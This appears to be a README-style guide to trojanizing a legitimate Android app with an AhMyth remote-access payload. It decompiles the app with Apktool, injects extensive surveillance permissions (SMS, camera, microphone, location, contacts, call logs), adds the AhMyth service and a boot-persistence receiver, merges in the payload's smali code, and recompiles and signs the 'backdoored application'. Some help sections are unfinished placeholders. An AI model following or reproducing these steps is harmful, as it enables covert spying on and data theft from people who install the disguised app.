## <div align="center">Prerequisites</div>
- [Apktool](https://GitHub.com/iBotPeaches/apktool)
- A properly configured, decompiled AhMyth payload
- Patience

<br></br>
## <div align="center">Boot Method</div>
01. Decompile the original application using *Apktool*.
```
apktool d original.apk
```
```
java -jar apktool.jar d original.apk
```
<br></br>

#
02. Enter the decompiled application folder and open the *AndroidManifest.xml* file in an editor such as *Visual Studio Code* or *Sublime*.
<br></br>

#
03. Copy the payload permissions from the *"Payload Permissions"* dropdown tab below, and inject them with the applications existing permissions, then save the file. Follow the dropdown *"Help"* tab to view an example if you get stuck.
<details>
  <summary>Payload Permissions</summary>

```xml
<uses-permission android:name="android.permission.WAKE_LOCK"/>
<uses-permission android:name="android.permission.CAMERA"/>
<uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
<uses-permission android:name="android.permission.WRITE_SETTINGS"/>
<uses-permission android:name="android.permission.WRITE_SECURE_SETTINGS"/>
<uses-permission android:name="android.permission.INTERNET"/>
<uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
<uses-permission android:name="android.permission.READ_SMS"/>
<uses-permission android:name="android.permission.SEND_SMS"/>
<uses-permission android:name="android.permission.RECEIVE_SMS"/>
<uses-permission android:name="android.permission.WRITE_SMS"/>
<uses-feature android:name="android.hardware.camera"/>
<uses-feature android:name="android.hardware.camera.autofocus"/>
<uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
<uses-permission android:name="android.permission.READ_PHONE_STATE"/>
<uses-permission android:name="android.permission.READ_CALL_LOG"/>
<uses-permission android:name="android.permission.PROCESS_OUTGOING_CALLS"/>
<uses-permission android:name="android.permission.READ_CONTACTS"/>
<uses-permission android:name="android.permission.RECORD_AUDIO"/>
<uses-permission android:name="android.permission.MODIFY_AUDIO_SETTINGS"/>
<uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
<uses-permission android:name="android.permission.ACCESS_BACKGROUND_LOCATION"/>
<uses-permission android:name="android.permission.INSTALL_PACKAGE"/>
```
</details>

<details>
  <summary>ℹ️ Help</summary>

- Original Manifest Before Injection
Picture here
<br></br>

- Original Manifest After Injection
Picture here
</details>
<br></br>

#
04. Copy the payload *Service* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<service android:enabled="true" android:exported="false" android:name="ahmyth.mine.king.ahmyth.MainService"/>
```
<details>
  <summary>ℹ️ Help</summary>

INFO HERE
<br></br>

- Before
Picture here
<br></br>

- After
Picture here
</details>
<br></br>

#
05. Copy the payload *Receiver* below, and inject it with the applications existing services, if there are no existing services in the original application's manifest then inject it before the closing `</application>` tag, then save the file. Follow the dropdown *"Help"* example for further help.
```xml
<receiver android:enabled="true" android:exported="true" android:name="ahmyth.mine.king.ahmyth.MyReceiver">
    <intent-filter>
        <action android:name="android.intent.action.BOOT_COMPLETED"/>
    </intent-filter>
</receiver>
```
<details>
  <summary>ℹ️ Help</summary>

INFO HERE
<br></br>

- Before
Picture here
<br></br>

- After
Picture here
</details>
<br></br>

#
06. Head into the Decompiled APK folder of your AhMyth Payload and enter the `smali` directory.
<br></br>

#
07. Copy the payload folders inside the `smali` directory, excluding the `android` and `androidx` folders.
<br></br>

#
08. Head back into the decompiled application we're backdooring, and create a new *smali_classesX* directory (where *X* refers to the directory's respective numbering), click to the dropdown tab below to see more information about creating *smali_classesX* directories appropriately.

<details>
  <summary>Creating "smali_classes(X)" Directories Appropriately</summary>

INFO HERE.
<br></br>

- Before
Picture here
<br></br>

- After
Picture here

</details>
<br></br>

#
09. Paste the copied AhMyth payload folders into the newly created *smali_classesX* directory.
<br></br>

#
10. Close everything, and recompile the backdoored application using *Apktool*.
```
apktool b original -o Ahmyth.apk
```
```
java -jar apktool.jar b original -o Ahmyth.apk
```
<br></br>

#
11. Sign the backdoored application using an APK signer such as [Uber APK Signer](https://GitHub.com/patrickfav/uber-apk-signer)